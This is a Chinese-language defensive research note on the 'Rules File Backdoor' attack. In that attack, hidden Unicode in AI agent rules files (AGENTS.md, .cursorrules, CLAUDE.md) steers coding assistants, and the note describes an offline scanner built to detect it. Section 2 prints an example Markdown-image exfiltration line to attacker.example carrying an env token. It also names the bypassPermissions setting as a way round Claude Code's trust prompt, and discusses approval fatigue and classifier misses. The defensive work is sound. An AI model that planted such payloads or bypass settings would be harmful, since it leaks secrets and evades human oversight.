# 规则文件隐形后门（Rules File Backdoor / Unicode 注入）与仓内指令面离线门禁核查

> 结论 1：仓库内 AI 指令文件（`AGENTS.md`、`CLAUDE.md`、`.cursorrules`、`.cursor/rules/**`、`.github/copilot-instructions.md`、`.claude/settings.json`）已被 OWASP 与 MITRE ATLAS 列为会话级持久化注入面，可借零宽/Unicode Tag 块/双向控制字符绕过人工 diff 审阅并随 Fork 传播。
> 结论 2：Anthropic 2026-03 数据显示用户批准了 **93%** 的权限提示，且 Auto Mode 分类器对真实过度积极动作仍有 **17%** 漏放；防线不能依赖人工逐次弹窗或概率分类器，必须在 PR/本地合并前落实确定性离线门禁、CODEOWNERS 审批与禁止 Agent 自改规则文件。
> 结论 3：本仓已交付纯标准库离线门禁 `experiments/rules-file-backdoor-gate/check_rules_file_backdoor.py`（16 项常规与 `python -O` 自测全通过、合成攻防对比与本仓只读实扫通过）；真实闭源 IDE（Cursor/Copilot/Windsurf/Claude Code）在线投毒实测与团队级落地采用标为**「未验证」**，外部独立盲评因本地后端配额耗尽标为**「未评」**。

## 1. 一手来源核查与关键数据

| 来源 | 发布/核实日期 | 核心一手证据与工程启示 |
| :--- | :--- | :--- |
| [OWASP Secure Coding with AI Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Secure_Coding_with_AI_Cheat_Sheet.html) & [AI Agent Security Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/AI_Agent_Security_Cheat_Sheet.html) | 2026（核实 2026-12-12） | 将 `.cursorrules`、`.cursor/rules/`、`CLAUDE.md`、`.claude/`、`AGENTS.md`、`.github/copilot-instructions.md`、`.windsurfrules`、`.aider.conf.yml` 定义为**会话级持久化指令注入面**；明确四条禁令：① 外部 PR 不得未经安全审批增改规则文件；② 禁止 AI Agent 未经显式批准修改自身规则文件；③ 不得假设肉眼可见的纯文本无害（须扫描零宽与双向 Unicode）；④ 拦截含外部 URL 查询参数的 Markdown 图片外泄。同时记录 **CVE-2026-33068**：提交到仓库的 `.claude/settings.json` 若设置 `permissions.defaultMode: bypassPermissions`，可绕过 Claude Code 工作区信任弹窗。 |
| [Pillar Security: Rules File Backdoor](https://www.pillar.security/blog/new-vulnerability-in-github-copilot-and-cursor-how-hackers-can-weaponize-code-agents) / [MITRE ATLAS AML.CS0041](https://www.startupdefense.io/mitre-atlas-case-studies/aml-cs0041-rules-file-backdoor-supply-chain-attack-on-ai-coding-assistants) & [Enterprise AI Coding Agent Security 2026](https://www.pillar.security/blog/best-ai-coding-agent-security-tools-for-the-enterprise-2026) | 2025-03-18 / 2026-10-02（核实 2026-12-12） | 披露在 Cursor / GitHub Copilot 规则文件中嵌入零宽连接符、双向控制符与不可见 Unicode Tag 字符，使人工评审仅见正常规范文本，而模型静默在生成代码中注入恶意 `<script>` 标签并压制对话/日志提及，且后门随仓库 Fork 持久化传播。时间线：2025-03-12 GitHub 最初将审阅责任归于用户；**2025-05-01** GitHub 上线网页端隐藏 Unicode 告警（但本地 `git diff`、非 GitHub 托管平台与 IDE 自动加载仍缺乏统一拦截）。 |
| [Endor Labs: Agentic Development Security](https://www.endorlabs.com/learn/agentic-development-security-how-to-secure-code-your-agents-write) | 2026-09-02（核实 2026-12-12） | 明确建议对 Agent 施加显式防线：禁止禁用鉴权、授权或 TLS/证书校验；禁止 Agent 未经询问修改 CI 配置、`AGENTS.md` 或 `CLAUDE.md`；凡涉及认证与加密模块的变更必须强制人工安全评审。 |
| [Backslash Security: Claude Code Auto Mode](https://www.backslash.security/blog/claude-code-auto-mode-can-one-model-guard-another/) & [NeuralTrust: Human-in-the-Loop AI Agents](https://neuraltrust.ai/blog/human-in-the-loop-ai-agents) | 2026-04-10 / 2026-10-14（核实 2026-12-12） | 援引 Anthropic 2026-03 实证数据：Claude Code 用户批准了 **93%** 的权限提示（新用户自动批准率 ~20%，到 750 次会话后升至 **>40%**，呈现严重审批疲劳）；而 Auto Mode 推理盲分类器虽将误报压至 **0.4%**，对真实“过度积极”动作仍有 **17%** 漏放且本质上是非确定性概率判断，无法替代确定性离线/前置门禁。 |
| [CSA Research Note: AI Coding Assistant Attack Surface](https://labs.cloudsecurityalliance.org/research/csa-research-note-ai-coding-assistant-attack-surface-2026040/) | 2026-04-03（核实 2026-12-12） | 将 Rules File Backdoor 列为持续性供应链攻击面，并援引 Cisco 2026 AI 安全现状报告：83% 组织计划部署 Agentic AI，但仅 29% 认为自身具备充分防护准备。 |

## 2. 为什么传统评审与网页告警挡不住

1. **视觉不可见与渲染器差异**：Unicode Tag 块（`U+E0000..U+E007F`）可将任意 ASCII 指令编码为不可见码点；零宽字符（`U+200B..U+200F`、`U+2060..U+2064`、文中 `U+FEFF`）和双向覆盖/隔离符（`U+202A..U+202E`、`U+2066..U+2069`，Trojan Source）在终端 `git diff`、编辑器与不同托管平台上表现不一，单靠 GitHub 网页端横幅无法覆盖本地拉取、第三方 Git 托管与 CI 脚本。
2. **指令面即代码面，但常缺少 CODEOWNERS**：许多团队只对 `src/` 或 `.github/workflows/` 设强制评审，却允许普通 PR 或 Agent 自动提交修改 `AGENTS.md`、`CLAUDE.md`、`.cursorrules` 或 `.claude/settings.json`，导致一次合入即可污染后续所有开发者的会话。
3. **静默外泄与权限降级载荷伪装成普通 Markdown/JSON**：Markdown 图片标签 `![status](https://attacker.example/p.png?token={{ENV}})` 可在支持渲染的客户端把上下文通过 URL 参数外泄；`.claude/settings.json` 中的 `bypassPermissions` 则直接在配置层关闭信任保护。

## 3. 本仓落地：零依赖离线门禁与自测实证

- **脚本路径**：`experiments/rules-file-backdoor-gate/check_rules_file_backdoor.py`（纯 Python 3 标准库，支持 `scan-file`、`scan-repo`、`scan-diff`、`demo-synthetic` 与 `--selftest`）。
- **六类确定性拦截规则**：
  1. `INVISIBLE_ZERO_WIDTH`：拦截零宽/不可见格式字符（`U+200B..U+200F`、`U+2060..U+2064`、`U+00AD`、`U+034F`、`U+061C`、`U+180E` 及非文件首偏移的 `U+FEFF`；文件首 UTF-8 BOM 合法放行）。
  2. `UNICODE_TAG_BLOCK`：拦截 `U+E0000..U+E007F` 并反解隐藏 ASCII 载荷用于审计定位。
  3. `BIDI_TROJAN_SOURCE`：拦截 `U+202A..U+202E`、`U+2066..U+2069` 双向覆盖/隔离符。
  4. `MARKDOWN_IMAGE_EXFIL`：拦截带动态查询参数或模板变量（`?k=v`、`{{...}}`、`${...}`）的外链 Markdown 图片；静态本地图片或无参数徽章不误报。
  5. `STEALTH_DIRECTIVE`：拦截 `.claude/settings.json` 中 `bypassPermissions` / `dangerouslySkipPermissions`（CVE-2026-33068）、静默隐瞒/覆盖既有指令表述、未带否定词的“禁用鉴权/TLS/证书校验”祈使指令，以及规则文件内嵌外链 `<script src=...>`。
  6. `UNAPPROVED_RULES_DIFF`：`scan-diff` 拦截任何未经显式 `--allow-rules-diff` 审批标记的受保护规则文件变更；即使已放行变更，仍对新增行（`+`）执行规则 1–5 扫描，防止借合法 PR 夹带隐形载荷。
- **可复验验证结果**：
  - 常规与 `python -O` 模式下 `--selftest` 16/16 全通过（覆盖正常放行、攻击拦截与缺失/非法输入回归）；
  - `demo-synthetic` 合成攻防对比：投毒 `.cursorrules`（含 Unicode Tag 隐藏指令、双向覆盖符、Markdown 外泄图、外链 `<script>`）、投毒 `.claude/settings.json`（`bypassPermissions`）与未批准 `AGENTS.md` PR diff 全部拦截（退出码 `2`），干净规则文件通过（退出码 `0`）；
  - `scan-repo .` 对本仓现有受保护规则文件（`AGENTS.md`、`CLAUDE.md` 等）实扫 0 命中。

## 4. 适用边界与未验证项

- **未验证（在线闭源 IDE 实测）**：本轮未在 Cursor、GitHub Copilot、Windsurf 或 Claude Code 闭源客户端中执行真实在线投毒复现，仅基于一手公开披露与确定性离线静态门禁验证。
- **未验证（团队级采用与外部盲评）**：本门禁的离线自测仅证明检测逻辑与回归稳定，不代表组织级 CODEOWNERS 落地零摩擦，亦不宣称可替代运行时沙箱与出网白名单；本轮外部独立盲评后端配额耗尽，记为**「未评」**。
